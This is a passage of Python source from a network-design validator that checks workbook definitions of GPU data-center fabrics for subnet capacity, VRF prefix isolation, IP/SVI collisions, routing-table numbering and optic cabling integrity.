    validate_excel.py then copies the workbook; the parser only runs at
    `make generate`. Without this check a bad target would sail through the
    documented first step and only fail later, which is the wrong place to learn
    that a switch name is misspelled.

    Delegates to the parser so there is exactly one implementation of the rules;
    a second copy here would drift and start disagreeing about what is valid.
    """
    try:
        from excel_parser import (
            parse_custom_config_sheet,
            switches_by_function_from_nodes,
            servers_by_function_from_nodes,
            CustomConfigError,
        )
    except ImportError:  # pragma: no cover - parser always ships beside this
        return
    try:
        parse_custom_config_sheet(
            ws,
            switches_by_function=switches_by_function_from_nodes(parsed_nodes),
            servers_by_function=servers_by_function_from_nodes(parsed_nodes),
        )
    except CustomConfigError as exc:
        result.error('Custom_Config', str(exc))


def validate_prefix_alignment(settings, parsed_vlans, result):
    """ERA-40: an isolated VRF's subnet must not fall inside the advertised supernet.

    `ERA_PREFIXES` rule 10 is `<loopback_base>.0/21 max-prefix-len 24`, and it
    is applied outbound toward `cust-net-edge`. Any subnet that lands inside
    that supernet at /24 or shorter is therefore advertised *automatically*,
    with no explicit rule naming it.

    That is exactly what makes it dangerous. A GPU (East/West compute) VLAN
    given an address inside the loopback range would be published to the
    customer network by a rule that never mentions it — an isolation failure
    with nothing in the workbook or the generated config that looks wrong.

    The converse direction (an advertised subnet with no coverage) is handled
    by the parser, which adds an explicit rule for any INBAND/OOB subnet the
    supernet misses. It is asserted end-to-end in
    `tests/test_prefix_alignment.py` against the shipped workbooks; here we
    guard the direction the parser cannot fix for itself.
    """
    lb = str((settings or {}).get('loopback_base') or '').strip()
    if not lb:
        return
    try:
        supernet = ipaddress.ip_network(f'{lb}.0/21', strict=False)
    except ValueError:
        # loopback_base itself is validated elsewhere; nothing to do here.
        return

    for vlan in parsed_vlans or []:
        vrf = str(vlan.get('vrf') or '').strip().upper()
        subnet = str(vlan.get('subnet') or '').strip()
        if not vrf or '/' not in subnet:
            continue
        try:
            net = ipaddress.ip_network(subnet, strict=False)
        except ValueError:
            continue

        if vrf in _ISOLATED_VRFS:
            if net.prefixlen <= 24 and net.subnet_of(supernet):
                result.error(
                    "VLANs & Profiles",
                    f"VLAN {vlan.get('id') or vlan.get('name')}: subnet "
                    f"{subnet} is in VRF {vrf}, which must stay isolated, but "
                    f"it falls inside the advertised supernet {supernet} "
                    f"(ERA_PREFIXES rule 10, max-prefix-len 24). It would be "
                    f"advertised to cust-net-edge by a rule that never names "
                    f"it. Move it outside {supernet}.")
        elif vrf in _SEPARATELY_ROUTED_VRFS:
            continue
        elif vrf not in _ADVERTISED_VRFS:
            result.warn(
                "VLANs & Profiles",
                f"VLAN {vlan.get('id') or vlan.get('name')}: VRF {vrf!r} is "
                f"classified neither advertised {sorted(_ADVERTISED_VRFS)} nor "
                f"isolated {sorted(_ISOLATED_VRFS)}. Its subnet {subnet} will "
                f"NOT be advertised to cust-net-edge unless it happens to fall "
                f"inside {supernet}. If it should be reachable externally, the "
                f"prefix-list derivation needs to know about this VRF.")


def validate_dataplane_subnet_capacity(parsed_nodes, parsed_vlans, result):
    """ERA-42: hard-fail when a data-plane VLAN subnet can't hold the servers
    assigned to it. Reuses the parser's `_dataplane_host_ips` allocator so this
    check never diverges from the actual assignment. Covers the L2 bond subnets:
    compute -> CPU/In-Band VLAN (1 addr/node), storage/support -> their VLAN
    (2 addrs/node). GPU subnets are checked by
    `validate_gpu_subnet_capacity`, which owns the ADR-0062 `.50` layout; the
    exemption that used to live here is why 2-4-3-200/largescale shipped
    addressing 27 of 32 nodes with no error reported.
    """
    def _subnet_for(*keys):
        for v in parsed_vlans:
            nm = str(v.get('name') or '').lower()
            if any(k in nm for k in keys):
                return v.get('subnet')
        return None

    counts = Counter()
    for n in parsed_nodes:
        if n.get('enabled') is False or n.get('is_air_documentary'):
            continue
        counts[classify_host_role(n.get('function') or n.get('name') or '')] += 1

    # (role bucket, subnet, addrs/node, legacy /24 start, stride, label)
    checks = [
        (('compute',), _subnet_for('cpu', 'in-band', 'inband'), 1, 201, 1, 'CPU/In-Band'),
        (('storage',), _subnet_for('storage'), 2, 101, 2, 'Storage'),
        (('support', 'k8s', 'bcme'), _subnet_for('support'), 2, 101, 2, 'Support'),
    ]
    for roles, subnet, per_node, start, stride, label in checks:
        n = sum(counts.get(r, 0) for r in roles)
        if not subnet or n == 0:
            continue
        try:
            # Parsed purely to skip malformed subnets; the shape of the subnet
            # no longer changes what this check does, now that /24 has no
            # special case.
            ipaddress.ip_network(subnet, strict=False)
        except ValueError:
            continue  # malformed subnet already reported elsewhere
        # the LAST node must fit the subnet
        # `total=n` so this models what the parser will ACTUALLY allocate,
        # including the repack-from-the-bottom path. Without it the validator
        # evaluates the legacy `.201` layout and reports a shortfall the
        # generator no longer has — crying wolf, which is how a guard gets
        # ignored.
        if _dataplane_host_ips(subnet, n - 1, per_node, start, stride,
                               total=n) is None:
            # How many actually fit, so the operator sees the shortfall rather
            # than just "too small".
            fits = 0
            while (fits < n
                   and _dataplane_host_ips(subnet, fits, per_node, start,
                                           stride, total=n) is not None):
                fits += 1
            # No /24 special case. This check used to `continue` on /24
            # entirely, which hid the real defect: the allocator's legacy
            # `.201` base left only 54 usable slots in a /24, so four shipped
            # largescale workbooks addressed barely half their compute nodes
            # (2-8-9-800 and 2-8-9-400-SP 54 of 128, 2-4-5-800 54 of 144,
            # 2-8-9-400 54 of 64) while `validate_excel` printed "No errors
            # found". The identical 54 across four different architectures was
            # the tell — one constant, not four undersized subnets.
            #
            # The subnets were never too small: only .0 and .1 were in use
            # below .201, leaving 197 free addresses. `_dataplane_host_ips`
            # now repacks from the bottom when the legacy base will not seat
            # everyone, so a /24 that still does not fit is genuinely too
            # small and earns the same hard error as any other prefix.
            result.error(
                "VLANs & Profiles",
                f"{label} VLAN subnet {subnet} holds only {fits} of {n} "
                f"server(s) at {per_node} address(es) each — the remaining "
                f"{n - fits} get NO {label.lower()} address. Widen the subnet "
                f"or reduce the host count.")


_GPU_RAIL_VLAN_RE = re.compile(r'^gpu[\s_-]*rail[\s_-]*\d+', re.IGNORECASE)
# Plane-aggregate rows. Deliberately as strict as the parser's own
# `^gpu_plane(\d+)$` (excel_parser.py, where `gpu_planes` is built): a name the
# parser does not accept as a plane falls through to its flat path on a
# different per-node stride, so a looser pattern here would size the subnet by
# a rule the generator is not using.
_GPU_PLANE_VLAN_RE = re.compile(r'^gpu_plane\d+$', re.IGNORECASE)
_GPU_ANY_VLAN_RE = re.compile(r'^gpu', re.IGNORECASE)


def _gpu_nics_per_compute_node(wb):
    """Largest GPU NIC count on any one compute node, read from the Wire Map.

    Only aggregate (`single` / dual-plane) subnets need this: in the per-rail
    modes each subnet holds exactly one address per node. Returns 0 when the
    Wire Map is unavailable, and callers then fall back to the parser's own
    floor so this check can never invent a shortfall the generator does not have.
    """
    if wb is None or 'Wire Map' not in getattr(wb, 'sheetnames', []):
        return 0
    ws = wb['Wire Map']
    try:
        col_map = build_wiremap_column_map(ws)
    except ValueError:
        return 0  # malformed header already reported elsewhere
    per_node = Counter()
    for row in ws.iter_rows(min_row=2, values_only=True):
        profile = _wm_cell(row, col_map, 'network_profile')
        if not profile.lower().startswith('gpu'):
            continue
        name = _wm_cell(row, col_map, 'system_name')
        if name:
            per_node[name] += 1
    return max(per_node.values()) if per_node else 0


def validate_gpu_subnet_capacity(wb, parsed_nodes, parsed_vlans, settings, result):
    """ADR-0062: hard-fail when a GPU subnet cannot seat every compute node.

    Calls the same allocator the parser uses (`gpu_ip_allocation`), so this
    gate can never diverge from the actual assignment — the failure mode that
    let the CPU-subnet version of this bug ship four times over.

    Per-node demand, keyed off the row name because that is what the parser
    branches on:
      gpu_rail<N> / gpu_rail<R>_plane<P> -> 1 address per node per subnet
      gpu_plane<N> (plane aggregate)     -> a fixed DUAL_PLANE_NICS_PER_NODE
                                            block per node, which is what the
                                            parser reserves there regardless of
                                            how many NICs the node really has
      any other gpu row (flat `single`)  -> one per GPU NIC, from the Wire Map
    """
    n = sum(1 for node in (parsed_nodes or [])
            if node.get('enabled') is not False
            and not node.get('is_air_documentary')
            and classify_host_role(node.get('function') or node.get('name') or '')
            == 'compute')
    if not n:
        return

    mode = str((settings or {}).get('gpu_vlan_mode') or 'single').strip().lower()
    aggregate_per_node = 0
    if mode not in ('per_rail', 'per_rail_per_plane'):
        # Mirror the parser's `max(len(gpu ifaces), 2)` floor so a missing
        # Wire Map cannot manufacture a shortfall that does not exist.
        aggregate_per_node = max(_gpu_nics_per_compute_node(wb), 2)
    # The parser takes its plane branch on `gpu_planes and wiremap_rows`, and
    # without a Wire Map it falls through to the flat path instead. Track the
    # same condition so we do not apply the plane stride the parser skipped.
    has_wiremap = 'Wire Map' in getattr(wb, 'sheetnames', []) if wb else False

    for vlan in (parsed_vlans or []):
        name = str(vlan.get('name') or '')
        subnet = vlan.get('subnet')
        if not name or not subnet or not _GPU_ANY_VLAN_RE.match(name):
            continue
        if _GPU_RAIL_VLAN_RE.match(name):
            per_node = 1
        elif _GPU_PLANE_VLAN_RE.match(name) and has_wiremap and aggregate_per_node:
            # A plane aggregate is sized by the block the parser RESERVES, not
            # by the NICs the node populates: it hands out a fixed block per
            # node and indexes into it, so a subnet that seats every node's
            # real NIC count can still run out mid-fabric. Sizing this by the
            # Wire Map count is what let the gate pass workbooks the parser
            # then rejected, which is the exact divergence it exists to stop.
            per_node = DUAL_PLANE_NICS_PER_NODE
        else:
            per_node = aggregate_per_node
        if per_node < 1:
            continue
        try:
            gpu_host_ips(subnet, n - 1, per_node)
        except GpuSubnetTooSmallError as exc:
            # Below the prefix floor no host count fits, so the shortfall
            # arithmetic below would be meaningless.
            result.error("VLANs & Profiles", f"GPU VLAN {name}: {exc}")
            continue
        except GpuCapacityError:
            # `gpu_capacity` reports how many DO fit, so the operator sees the
            # shortfall rather than just "too small".
            fits = gpu_capacity(subnet, per_node)
            result.error(
                "VLANs & Profiles",
                f"GPU VLAN {name} subnet {subnet} holds only {fits} of {n} "
                f"compute node(s) at {per_node} address(es) each from offset "
                f".{GPU_HOST_START_OFFSET} — the remaining {max(n - fits, 0)} "
                f"get NO GPU address. Widen the subnet or reduce the host count.")


def fabric_claimed_ips(subnet, gateway, svi_switch_count):
    """The addresses the FABRIC takes at the bottom of a data VLAN.

    ``network + 1`` (or the declared gateway) is the VRR/anycast address, and
    each SVI-bearing switch then takes one more from the host range with the
    gateway excluded — exactly what ``_svi_switch_ip`` emits into the configs.
    Returns ``{address: owner}``.
    """
    claimed = {}
    try:
        gw = _svi_gateway_ip(subnet, gateway)
    except Exception:  # pragma: no cover - malformed subnet reported elsewhere
        return claimed
    claimed[gw] = "VRR / anycast gateway"
    for core_num in range(1, max(int(svi_switch_count or 0), 0) + 1):
        addr = _svi_switch_ip(subnet, gateway, core_num)
        claimed.setdefault(addr, f"switch SVI (core-{core_num:02d})")
    return claimed


def find_dataplane_svi_collisions(host_ips, fabric_ips):
    """``[(address, host_label, fabric_owner)]`` for server IPs the fabric owns.

    ``host_ips`` is ``[(label, 'a.b.c.d/NN' or 'a.b.c.d')]``; ``fabric_ips`` is
    the ``{address: owner}`` map from :func:`fabric_claimed_ips`.
    """
    hits = []
    for label, ip_str in host_ips:
        addr = str(ip_str).split('/')[0]
        owner = fabric_ips.get(addr)
        if owner:
            hits.append((addr, label, owner))
    return hits


def _build_devices_inputs(wb):
    """build_devices() arguments from the legacy views, as the generator reads them."""
    from excel_parser import (_build_wiremap_row_list, build_nodes_function_map,
                              parse_node_mgmt_mapping, parse_nodes, parse_settings,
                              parse_vlans)
    if 'Switch Data' in wb.sheetnames and 'Host Data' in wb.sheetnames:
        nodes = _parse_intake_nodes(wb)
    else:
        nodes = parse_nodes(wb['Nodes'])
    settings = parse_settings(wb['Settings']) if 'Settings' in wb.sheetnames else {}
    vlans = (parse_vlans(wb['VLANs & Profiles'])
             if 'VLANs & Profiles' in wb.sheetnames else [])
    node_oob_mapping, wiremap_rows = {}, None
    if 'Wire Map' in wb.sheetnames:
        ws_wm = wb['Wire Map']
        ws_air_only = wb['Air_Only'] if 'Air_Only' in wb.sheetnames else None
        fmap = build_nodes_function_map(nodes)
        disabled = {(n.get('name') or '').strip() for n in nodes
                    if n.get('status') == 'Disabled' and n.get('name')}
        node_oob_mapping = parse_node_mgmt_mapping(ws_wm)
        wiremap_rows = _build_wiremap_row_list(
            ws_wm, ws_air_only, nodes_function_map=fmap,
            disabled_names=disabled)
    mode = str(settings.get('gpu_vlan_mode', 'single')).strip().lower()
    if mode not in ('single', 'per_rail', 'per_rail_per_plane'):
        mode = 'single'
    return nodes, vlans, node_oob_mapping, wiremap_rows, mode


def validate_gpu_routing_tables(wb, result, *, deploy_in_air):
    """ERA-256 / ADR-0184: every GPU NIC of a host needs its own routing table.

    Runs the generator's own build_devices() and checks the `table` values it
    emits (excel_parser.gpu_routing_table_problems), so the check and the
    renderer use one formula. Tables are not renumbered: a workbook whose GPU
    VLANs make two NICs of one host share a table, or land on a kernel table
    or bond0's table, is rejected.
    """
    from excel_parser import DeclaredIpError, _parse_intake_host_declarations, build_devices
    intake = 'Host Data' in wb.sheetnames and 'Switch Data' in wb.sheetnames
    if not intake and 'Nodes' not in wb.sheetnames:
        return
    try:
        nodes, vlans, node_oob_mapping, wiremap_rows, mode = _build_devices_inputs(wb)
        devices = build_devices(nodes, vlans, node_oob_mapping, wiremap_rows,
                                gpu_vlan_mode=mode,
                                declared_ips=_parse_intake_host_declarations(wb) if intake else None,
                                deploy_in_air=deploy_in_air)
    except (DeclaredIpError, ValueError):
        return  # reported by validate_host_addresses / the address checks
    common = {vlan_common_key(v): v['id'] for v in vlans if v.get('subnet')}
    # Compute hosts by role, not by an allocated bond0 address: without the CPU
    # network the generator allocates no bond0 or GPU addresses at all, which
    # left the table check nothing to look at.
    bonded = sorted(n for n, d in devices.items()
                    if d.get('bond_ip') or d.get('role') == 'compute')
    if bonded and common.get('cpu') is None:
        more = f" (and {len(bonded) - 1} more host(s))" if len(bonded) > 1 else ""
        result.error(
            "Network Data",
            f"{bonded[0]}{more}: bond0 needs the CPU network, but no network row is the "
            f"CPU fabric. The renderers take bond0's routing table, network and "
            f"gateway from the row whose Fabric Name is 'CPU' or 'CPU/...' "
            f"(e.g. 'CPU/In-Band'); without it Air puts bond0 in table 300 with "
            f"no gateway. Name the CPU network that way (ADR-0184).")
    # Only the physical netplan uses the single-plane GPU VLAN as a table, and
    # only for a host with an addressed GPU NIC; Air numbers its tables from
    # it and skips the kernel ones.
    routed = any(_addressed_gpu_nics(d, (d or {}).get('gpu_ips') or []) for d in devices.values())
    single = common.get('gpu') if mode == 'single' and not deploy_in_air and routed else None
    for msg in gpu_routing_table_problems(devices, vlans, cpu_vlan=common.get('cpu'),
                                          single_plane_vlan=single):
        result.error(
            "Network Data",
            f"{msg}. Each GPU NIC on a host needs its own policy-routing "
            f"table (table = GPU VLAN + (physical plane - 1) x 100, plus the "
            f"NIC's index within its plane in dual-plane mode). Renumber the "
            f"GPU VLANs so every host's tables are distinct and none is 0, "
            f"253, 254, 255 or the CPU VLAN (ADR-0184).")
    for msg in gpu_routing_coverage_problems(devices, vlans, deploy_in_air=deploy_in_air):
        result.error(
            "Network Data",
            f"{msg}. Every addressed GPU NIC needs its own source-routing "
            f"policy; set gpu_vlan_mode to match the GPU network rows "
            f"(ADR-0184).")


def _addressed_gpu_nics(dev, ips):
    """GPU NICs the server netplan addresses (physical template and Air): one
    per wired GPU interface while `gpu_ips` lasts (the allocator may reserve
    more than are wired)."""
    wired = [i for i in ((dev or {}).get('interfaces') or {}).get('gpu') or [] if i != 'eth0']
    return min(len(ips), len(wired))


def gpu_routing_coverage_problems(devices, vlans, *, deploy_in_air):
    """ERA-256 / ADR-0184: single-plane hosts (flat `gpu_ips`) whose addressed
    GPU NICs the renderers would leave without a source-routing policy: Air
    needs a common GPU row (a blank gateway falls back to the subnet's .1, as
    the generator does); the physical netplan gives only the first GPU NIC a
    policy."""
    gpu_row = next((v for v in vlans if v.get('subnet') and vlan_common_key(v) == 'gpu'), None)
    found = {}
    for host in sorted(devices or {}):
        ips = (devices[host] or {}).get('gpu_ips') or []
        addressed = _addressed_gpu_nics(devices[host], ips)
        if not addressed:
            continue
        if deploy_in_air and not gpu_row:
            found.setdefault(f"{addressed} addressed GPU NICs, but no network row is the "
                             f"common GPU fabric (Fabric Name 'GPU'), so "
                             f"Air renders them with no source-routing policy", []).append(host)
        elif not deploy_in_air and addressed > 1:
            found.setdefault(f"{addressed} addressed GPU NICs in single-plane mode, but the "
                             f"physical netplan gives only the first one a source-routing "
                             f"policy", []).append(host)
    return [f"{hosts[0]}{f' (and {len(hosts) - 1} more host(s))' if len(hosts) > 1 else ''}: {msg}"
            for msg, hosts in found.items()]


def validate_network_common_keys(wb, result):
    """ERA-256 / ADR-0184: the generator writes `common.<key>_network`,
    `_gateway` and `_vlan` for each network row under vlan_common_key(name)
    ("OOB/Backup" -> "oob", "CPU/In-Band" -> "cpu"), and a later row with the
    same key silently replaces an earlier one. The OOB and CPU keys feed the
    OOB host routes and DHCP and bond0's routing, so each must come from
    exactly one row, and `oob` from the VRF-OOB row.
    """
    if 'VLANs & Profiles' not in wb.sheetnames:
        return
    from excel_parser import parse_vlans
    try:
        vlans = parse_vlans(wb['VLANs & Profiles'])
    except (ValueError, KeyError, TypeError):
        return  # malformed rows are reported by the VLAN checks
    rows = {}
    for v in vlans:
        if v.get('subnet'):
            rows.setdefault(vlan_common_key(v), []).append(v)
    for key in ('oob', 'cpu'):
        same = rows.get(key, [])
        if len(same) > 1:
            names = ', '.join(f"'{v['name']}' (VLAN {v['id']})" for v in same)
            result.error(
                "Network Data",
                f"Networks {names} all map to common.{key}_network, "
                f"_gateway and _vlan, so the last one silently replaces the "
                f"others. Rename all but one so its Fabric Name is neither "
                f"'{key.upper()}' nor '{key.upper()}/...' (ADR-0184).")
    oob_vrf = [v for v in vlans if v.get('subnet') and str(v.get('vrf') or '').upper() == 'OOB']
    if oob_vrf and not rows.get('oob'):
        result.error(
            "Network Data",
            f"The VRF OOB network '{oob_vrf[0]['name']}' (VLAN {oob_vrf[0]['id']}) "
            f"must be named 'OOB' or 'OOB/...': the OOB host routes and DHCP "
            f"read common.oob_network and _gateway, which only that name sets; "
            f"under another name they fall back to defaults that may be off "
            f"the subnet (ADR-0184).")
    for v in rows.get('oob', []):
        if str(v.get('vrf') or '').upper() != 'OOB':
            result.error(
                "Network Data",
                f"Network '{v['name']}' (VLAN {v['id']}, VRF {v.get('vrf')}) "
                f"maps to common.oob_* but is not in VRF OOB; the OOB settings "
                f"must come from the VRF-OOB VLAN {OOB_TEMPLATE_VLAN} row. "
                f"Rename it so its Fabric Name is neither 'OOB' nor 'OOB/...' "
                f"(ADR-0184).")


def validate_host_addresses(wb, result, *, deploy_in_air):
    """ADR-0034 / ERA-43: every data-plane IP the operator typed into
    `Host Data` must be applicable exactly as written.

    A filled `IP` on a non-`eth0` Host Data row (bond0/bond1/GPU NIC) is a
    declaration; a blank one is an allocation request. Declarations must sit
    inside that interface's VLAN, off the gateway/SVI/GPU-fabric claims, agree
    across the members of one bond, and be unique fabric-wide -- including
    against what the allocator hands to hosts whose cells are blank.

    Delegates to the parser's `build_devices(declared_ips=...)`, the same
    call `make generate` gates on before it writes anything, so there is one
    implementation of the rules. Without declarations, only check physical
    DHCP reservations. Air generates its own MACs.
    """
    try:
        from excel_parser import (
            DeclaredIpError, _parse_intake_host_declarations, build_devices,
        )
    except ImportError:  # pragma: no cover - parser always ships beside this
        return
    if 'Host Data' not in wb.sheetnames or 'Switch Data' not in wb.sheetnames:
        return
    declared = _parse_intake_host_declarations(wb)
    if not declared:
        if not deploy_in_air:
            try:
                _physical_host_macs(_parse_intake_nodes(wb))
            except ValueError as exc:
                result.error('Host Data', str(exc))
        return
    print(f"  Checking {sum(len(v) for v in declared.values())} declared "
          f"data-plane IP(s) on {len(declared)} host(s)...")
    try:
        nodes, vlans, node_oob_mapping, wiremap_rows, mode = _build_devices_inputs(wb)
        build_devices(nodes, vlans, node_oob_mapping, wiremap_rows,
                      gpu_vlan_mode=mode, declared_ips=declared, deploy_in_air=deploy_in_air)
    except DeclaredIpError as exc:
        result.error('Host Data', str(exc))
    except ValueError as exc:
        result.error('Host Data', f"Could not check host addresses. {exc}")


def validate_dataplane_svi_collisions(parsed_nodes, parsed_vlans, result):
    """ERA-93: a server data-plane IP must never equal a fabric address.

    ADR-0058 fixed the ALLOCATOR — hosts now pack from ``network + 2 + one per
    SVI-bearing switch`` instead of reserving the gateway alone. Nothing
    CHECKED it, which is why ERA-92 cost a day: on a Support VLAN
    ``10.78.220.32/27`` the cores' SVIs were ``.34``/``.35`` and ``k8s-01`` was
    allocated exactly those, the gateway ``.33`` never ARPed, and the entire
    support data plane was dead while every validator reported green.

    With the allocator fixed this gate should never fire. That is the point: it
    exists so the next regression in the reservation arithmetic is caught here
    rather than in an Air sim.
    """
    def _subnet_and_gw(*keys):
        for v in parsed_vlans:
            nm = str(v.get('name') or '').lower()
            if any(k in nm for k in keys):
                return v.get('subnet'), v.get('gateway')
        return None, None

    svi_switches = sum(
        1 for n in parsed_nodes
        if n.get('enabled') is not False and not n.get('is_air_documentary')
        and canonical_category(n.get('function'), n.get('name')) in ('core', 'csl', 'cl')
    )
    # Mirror the parser: with no SVI-bearing switch found, assume the standard
    # pair rather than reserving nothing (see _svi_reserved_offsets).
    reserved = 2 + (svi_switches if svi_switches else 2)

    counts = Counter()
    for n in parsed_nodes:
        if n.get('enabled') is False or n.get('is_air_documentary'):
            continue
        counts[classify_host_role(n.get('function') or n.get('name') or '')] += 1

    checks = [
        (('compute',), _subnet_and_gw('cpu', 'in-band', 'inband'), 1, 201, 1, 'CPU/In-Band'),
        (('storage',), _subnet_and_gw('storage'), 2, 101, 2, 'Storage'),
        (('support', 'k8s', 'bcme'), _subnet_and_gw('support'), 2, 101, 2, 'Support'),
    ]
    for roles, (subnet, gateway), per_node, start, stride, label in checks:
        n = sum(counts.get(r, 0) for r in roles)
        if not subnet or n == 0:
            continue
        host_ips = []
        for idx in range(n):
            # `total=n` matters MOST here: repacking moves hosts down out of
            # the .201+ range and toward the bottom of the subnet, which is
            # exactly where the gateway and the per-switch SVIs live. Modelling
            # the legacy layout would check collisions against addresses no
            # node is actually given.
            ips = _dataplane_host_ips(subnet, idx, per_node, start, stride,
                                      reserved=reserved, total=n)
            if ips is None:
                break  # capacity is validate_dataplane_subnet_capacity's job
            host_ips += [(f"{label} server #{idx + 1}", ip) for ip in ips]

        fabric = fabric_claimed_ips(subnet, gateway, svi_switches or 2)
        for addr, host_label, owner in find_dataplane_svi_collisions(host_ips, fabric):
            result.error(
                "VLANs & Profiles",
                f"{label} VLAN {subnet}: {host_label} is allocated {addr}, "
                f"which the fabric already claims as the {owner}. A server and "
                f"a switch on the same address kill the segment — the gateway "
                f"stops resolving and the whole data plane goes dark, while "
                f"every reachability check still reports the link up. Widen the "
                f"VLAN subnet or move the fabric addressing.")


# Switch-to-switch fabric populations. These are the links the ERA guides size
# in whole ports, and the only ones where a partially-cabled cage is a defect
# rather than a design choice (an uplink profile is legitimately broken out and
# partly cabled, leaving spare capacity).
FABRIC_LINK_PROFILES = ('ISL', 'N/S Leaf Peer')


def validate_fabric_optic_integrity(wb, result):
    """Switch-to-switch links must be cabled in whole optics.

    Model-FREE on purpose. `validate_isl_matches_arch_model` returns early when
    `data-models/` is absent, so in the public distribution — where OEM
    submissions are validated — nothing checks the fabric links at all. This
    compares the workbook against itself and therefore runs everywhere.

    It also answers a narrower question than the model check, which is why it
    does not need a spec decision to be useful: whatever the RA figure turns out
    to be, a cage holding half a transceiver is wrong.

    Warning, not error, deliberately. `2-4-3-200` violates it today (its N/S
    peer is 7 cables across 4 holes), and failing `make import` for a shipped
    arch would block the release rather than inform it. Once that workbook is
    corrected this can be promoted.
    """
    if 'Wire Map' not in wb.sheetnames or 'VLANs & Profiles' not in wb.sheetnames:
        return

    breakouts = {}
    ws = wb['VLANs & Profiles']
    hdr = None
    for r in range(1, min(ws.max_row, 60) + 1):
        if str(ws.cell(r, 1).value or '').strip() == 'Profile':
            hdr = r
            break
    if hdr is None:
        return
    header = [str(ws.cell(hdr, c).value or '').strip() for c in range(1, ws.max_column + 1)]
    try:
        b_col = header.index('Breakout') + 1
    except ValueError:
        return
    for r in range(hdr + 1, ws.max_row + 1):
        name = ws.cell(r, 1).value
        if not name:
            break
        raw = str(ws.cell(r, b_col).value or '').strip()
        try:
            breakouts[str(name).strip()] = int(float(raw)) if raw else 1
        except ValueError:
            breakouts[str(name).strip()] = 1

    wm = wb['Wire Map']
    wm_header = [str(c.value or '').strip() for c in wm[1]]
    try:
        cols = {n: wm_header.index(n) for n in
                ('System Name (A)', 'Port (A)', 'System Name (B)',
                 'Port (B)', 'Network Profile')}
    except ValueError:
        return

    by_profile = {}
    for row in wm.iter_rows(min_row=2, values_only=True):
        if not row:
            continue
        profile = str(row[cols['Network Profile']] or '').strip()
        if profile not in FABRIC_LINK_PROFILES:
            continue
        for name_col, port_col in (('System Name (A)', 'Port (A)'),
                                   ('System Name (B)', 'Port (B)')):
            switch = str(row[cols[name_col]] or '').strip()
            port = str(row[cols[port_col]] or '').strip()
            if switch and port:
                by_profile.setdefault(profile, []).append((switch, port))

    for profile, cables in sorted(by_profile.items()):
        for switch, parent, got, want in find_partial_optics(
                cables, breakouts.get(profile, 1)):
            result.warn(
                "Wire Map",
                f"{switch} {parent} carries {got} of {want} cables on the "
                f"'{profile}' link. A {want}x breakout cage holds one "
                f"transceiver — {want - got} of its lanes are unwired, so the "
                f"optic and the faceplate port are half spent. Cable the "
                f"remaining sub-port(s) or move the link onto a full cage.")

    for switch, parent, profiles in find_shared_fabric_optics(by_profile):
        result.warn(
            "Wire Map",
            f"{switch} {parent} splits one transceiver across {' and '.join(profiles)}. "
            f"Each of those populations is sized separately in the ERA guides, so "
            f"a shared cage is counted against two budgets at once and neither "
            f"can be checked against the faceplate. Give each population its own "
            f"cage(s).")


def find_partial_optics(cables, breakout):
    """Holes carrying fewer than `breakout` cables.

    `cables` is an iterable of ``(switch, port)`` where port is ``swpN`` or
    ``swpNsX``. Returns ``[(switch, parent, got, want), ...]`` sorted.

    A cage fitted with a breakout transceiver carries exactly `breakout`
    cables; fewer means half a transceiver, which is not a thing you can buy.
    Ports with no sub-port suffix are not broken out and are never partial.
    """
    if not breakout or breakout < 2:
        return []
    seen = {}
    unbroken = set()
    for switch, port in cables:
        m = re.match(r'(swp\d+)(?:s(\d+))?$', str(port or '').strip())
        if not m:
            continue
        key = (switch, m.group(1))
        if m.group(2) is None:
            unbroken.add(key)
            continue
        seen.setdefault(key, set()).add(m.group(2))
    return sorted((sw, parent, len(subs), breakout)
                  for (sw, parent), subs in seen.items()
                  if (sw, parent) not in unbroken and len(subs) != breakout)


def find_shared_fabric_optics(cables_by_profile):
    """Holes whose cables are split across two fabric populations.

    `cables_by_profile` maps profile name -> iterable of ``(switch, port)``.
    Returns ``[(switch, parent, [profiles]), ...]`` sorted.

    One transceiver serving two populations is counted against two different
    RA budget lines, so neither line's arithmetic can be checked against the
    faceplate. Observed on `2-4-3-200`, where `core-01 swp30` puts `s0` in the
    N/S peer link and `s1` in the ISL.
    """
    owners = {}
    for profile, cables in (cables_by_profile or {}).items():
        for switch, port in cables:
            m = re.match(r'(swp\d+)(?:s\d+)?$', str(port or '').strip())
            if m:
                owners.setdefault((switch, m.group(1)), set()).add(profile)
    return sorted((sw, parent, sorted(profs))
                  for (sw, parent), profs in owners.items() if len(profs) > 1)


def validate_plane_symmetry(parsed_nodes, result):
    """ERA-45: warn on asymmetric per-role switch counts across GPU planes.

    Dual-plane fabrics normally have the same number of switches per role on
    plane1 and plane2 (e.g. 8 gs-plane1 spines <-> 8 gs-plane2). An asymmetry
    usually means a mislabeled or missing switch (an 8SU submission had a
    gs-plane spine given a gl-plane Function). A warning, not an error — the
    tool trusts the Function, and some designs may legitimately differ. Only
    compares when both planes of a role family are present (single-plane
    archs never warn).
    """
    counts = Counter()
    for n in parsed_nodes:
        if n.get('enabled') is False or n.get('is_air_documentary'):
            continue
        role = canonical_category(n.get('function'), n.get('name'))
        if role and (role.endswith('-plane1') or role.endswith('-plane2')):
            counts[role] += 1
    for base in ('gl', 'gs', 'gsl'):
        p1 = counts.get(f'{base}-plane1', 0)
        p2 = counts.get(f'{base}-plane2', 0)
        if p1 and p2 and p1 != p2:
            result.warn(
                "Nodes",
                f"Plane asymmetry: {p1} {base}-plane1 switch(es) but {p2} "
                f"{base}-plane2. Dual-plane fabrics are normally symmetric — "
                f"check for a mislabeled Function or a missing switch.")


# canonical_category() results that are E/W switches (excel_parser.CANONICAL_ROLES).
_EW_SWITCH_ROLES = frozenset({'gsl', 'gsl-plane1', 'gsl-plane2', 'gl-plane1', 'gl-plane2', 'gs-plane1', 'gs-plane2'})


def validate_inference_only(wb, settings, parsed_nodes, parsed_vlans, result):
    """ADR-0150: `inference_only_enabled` is Yes exactly on an ERA-00017 `NA` arch.

    Yes/No per ADR-0121 rules 3-4 (missing or blank = No). `Yes` means no E/W
    fabric, so any E/W switch, GPU NIC Wire Map row or GPU VLAN is an error.
    """
    settings = settings or {}
    arch = str(settings.get('architecture') or '').strip()
    raw = settings.get('inference_only_enabled')
    value = ('yes' if raw else 'no') if isinstance(raw, bool) else str(raw or '').strip().lower()
    if value not in ('', 'yes', 'no', 'true', 'false', '1', '0'):
        result.error("Settings", f"'inference_only_enabled' must be Yes/No (or yes/no/true/false), got {raw!r}.")
        return
    enabled = value in ('yes', 'true', '1')
    is_na = re.fullmatch(r'\d+-\d+-\d+-NA', arch) is not None
    if is_na and not enabled:
        result.error("Settings", f"Architecture '{arch}' is inference-only: set inference_only_enabled=Yes "
